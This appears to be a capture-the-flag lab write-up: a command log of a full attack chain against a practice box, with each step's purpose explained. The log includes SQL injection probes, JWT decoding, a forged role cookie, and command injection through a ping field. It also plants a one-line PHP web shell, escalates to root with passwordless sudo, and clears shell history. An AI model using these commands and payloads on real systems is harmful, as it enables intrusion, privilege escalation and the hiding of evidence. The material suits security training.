<div align="center">

# 📜 Command Log

**Every command used on Merry-Go-Round - what it does, and why we reached for it.**

`10.150.150.100` · `Ubuntu 18.04` · `4/4 flags`

</div>

---

Legend: each entry is `command` → **what it does** → *why we used it here*.

## 1 · Reconnaissance & Scanning

| Command | What it does | Why we used it |
| :--- | :--- | :--- |
| `timeout 5 bash -c 'cat < /dev/null > /dev/tcp/10.150.150.100/80'` | Opens a raw TCP connection using the bash `/dev/tcp` built-in, without any external tool. | Cheapest possible "is it alive" check before touching the target with nmap. |
| `nmap -sT -Pn --top-ports 200 --open -T4 10.150.150.100` | TCP connect scan of the 200 most common ports, skipping host discovery, showing only open ports. | Fast first look at the attack surface. |
| `nmap -sT -Pn -sV -p22,80,5000 10.150.150.100` | Same scan but with version detection on the ports we found. | A version string is a vulnerability hint - `Werkzeug 1.0.1` means a Flask dev server. |
| `python3 portscan.py` | Threaded connect scan over all 65535 TCP ports. | nmap only covers the ports you ask for; a full sweep found the 8xxx token services. |
| `nc 10.150.150.100 8834` | Connects to a port and prints whatever it sends. | The token ports greet you with a JWT and close - the hint that started the next phase. |

## 2 · Web Enumeration

| Command | What it does | Why we used it |
| :--- | :--- | :--- |
| `curl -s -i http://10.150.150.100/` | Sends an HTTP GET and prints headers plus body. | The response headers identify the server and the body shows what is hosted (the Apache default page). |
| `curl -s http://10.150.150.100:5000/` | Same, against the Flask app. | Found the login form and its cheeky comment. |
| `python3 dirfuzz.py -w common.txt 10.150.150.100 80,5000` | Brute forces directory and file names from a wordlist against both web servers. | Hidden routes are not linked anywhere - `/landing` and `/console` only exist if you ask for them. |
| `curl -s http://10.150.150.100:5000/landing` | Requests the landing page without any cookie. | Returned `Unauthorized` - tells us a check exists and where it happens. |
| `curl -s http://10.150.150.100:5000/console` | Requests the Werkzeug console. | It is a Python REPL in the web process - if it were unlocked, that is game over. |

## 3 · Information Disclosure

| Command | What it does | Why we used it |
| :--- | :--- | :--- |
| `curl -s -d '' http://10.150.150.100:5000/authenticate` | POSTs an empty form body to the login handler. | Flask debug mode prints a full traceback (with source code) when an exception is unhandled. `KeyError: 'uname'` did exactly that. |
| `for p in "admin'-- -" "' or 1=1-- -" ...; do curl -s -d "uname=$p&psw=x" ... \| wc -c; done` | Fires classic SQL injection payloads at the login form and measures the response size. | Negative result: every response was the same 926-byte page. It confirmed there was no SQL behind the form - useful to rule out. |

## 4 · Tokens & Credentials

| Command | What it does | Why we used it |
| :--- | :--- | :--- |
| `echo '<payload>' \| base64 -d` | Decodes the middle segment of a JWT. | JWT payloads are base64url, not encrypted - anyone holding the token can read the username and password. |
| `python3 crack.py common-passwords.txt hashes.txt` | Hashes every word in the list with md5/sha1 and compares to the captured hashes. | The tokens mixed plaintext with weak hashes; the box ships its own password list. |
| `echo -n sun \| md5sum` | Computes an md5 digest. | Verifies a cracked value against the hash in the token. |
| `echo 'UE9qdnI4Ukp3eHd1aktTZQo=' \| base64 -d` | Decodes the base64 password field of the `john` token. | It decoded to the web application's own password: `POjvr8RJwxwujKSe`. |

## 5 · Authentication & Authorization

| Command | What it does | Why we used it |
| :--- | :--- | :--- |
| `curl -s -i -d 'uname=john&psw=POjvr8RJwxwujKSe' http://10.150.150.100:5000/authenticate` | Logs in with the recovered credentials. | The 302 response and its `Set-Cookie: role=...` revealed the entire authorization model. |
| `echo -n 'john:user' \| sha256sum` | Hashes a string. | The JS file told us the cookie format is `sha256(username:role)` - so we can compute any role. |
| `curl -s -H 'Cookie: role=<hash>' http://10.150.150.100:5000/landing` | Sends a hand-crafted cookie. | User role → FLAG73, admin role → FLAG74. No signature, no server-side session, no expiry. |

## 6 · Remote Code Execution

| Command | What it does | Why we used it |
| :--- | :--- | :--- |
| `curl -s -H 'Cookie: role=<admin>' --data-urlencode 'target=127.0.0.1; id' http://10.150.150.100:5000/landing` | Injects a shell metacharacter into the IP field. | The server runs `os.popen("ping -c1 " + target)` - the `;` ends ping and runs our command. `--data-urlencode` keeps the payload intact. |
| `curl ... 'target=127.0.0.1; cat /home/twinkle/flag76.txt'` | Reads a file through the same injection. | One ping field became a full shell as `twinkle` - and FLAG76 was in the home directory. |

## 7 · Local Enumeration (as twinkle)

| Command | What it does | Why we used it |
| :--- | :--- | :--- |
| `id; hostname; uname -a` | Who am I, where am I, what kernel. | Establishes the privilege level and the kernel version (for exploit selection). |
| `cat /etc/passwd` | Lists local accounts. | Found the two human users: `happy` (1000) and `twinkle` (1001). |
| `ps aux \| grep -E 'door\|tcp-server' \| grep -v grep` | Lists running processes and their owners. | Shows which user runs each service - both ran as `twinkle`, so no free privilege. |
| `sudo -n -l` | Lists sudo rights without prompting for a password. | `sudo: a password is required` - no free root from this account. |
| `find / -perm -4000 -type f 2>/dev/null` | Finds setuid binaries. | The classic privilege-escalation check - all stock Ubuntu binaries, nothing exploitable. |
| `find /etc /var /opt /srv /usr/local /root -writable 2>/dev/null` | Finds everything our user can write to in sensitive paths. | The jackpot: `/var/www/html` - the Apache document root - was writable. |
| `ls -ld /var/www/html /home/happy` | Shows permissions and owner of specific directories. | `/var/www/html` is `777`; `/home/happy` is `770` and closed to us. |

## 8 · Lateral Movement & Privilege Escalation

| Command | What it does | Why we used it |
| :--- | :--- | :--- |
| `printf '%s' '<?php system($_GET["c"]); ?>' > /var/www/html/x.php` | Writes a tiny PHP web shell into the document root. | Anything in that directory is executed by Apache - and Apache runs as `happy`. |
| `curl -s 'http://10.150.150.100/x.php?c=id'` | Executes a command through the shell and prints it. | `uid=1000(happy)` - we are now the `happy` user, who is in the `sudo` group. |
| `sudo -n -l` | Lists sudo rights of the current user without a password. | `(ALL) NOPASSWD: ALL` - passwordless root. |
| `sudo -n id` | Runs a command as root. | `uid=0(root)` - confirmed. |
| `sudo -n cat /home/happy/flag75.txt` | Reads the root-only file as root. | FLAG75. |

## 9 · Cleanup

| Command | What it does | Why we used it |
| :--- | :--- | :--- |
| `rm -f /var/www/html/x.php` | Deletes the uploaded web shell. | Never leave a backdoor behind - even in a lab. |
| `ls -la /var/www/html` | Verifies the directory is back to its original state. | Proof that only `index.html` remains. |
| `history -c` / `unset HISTFILE` | Clears the shell history and stops it being written. | Operator hygiene after an engagement. |

---

<div align="center">

`▰▰▰▰▰▰▰▰▰▰` **END OF COMMAND LOG** `▰▰▰▰▰▰▰▰▰▰`

</div>
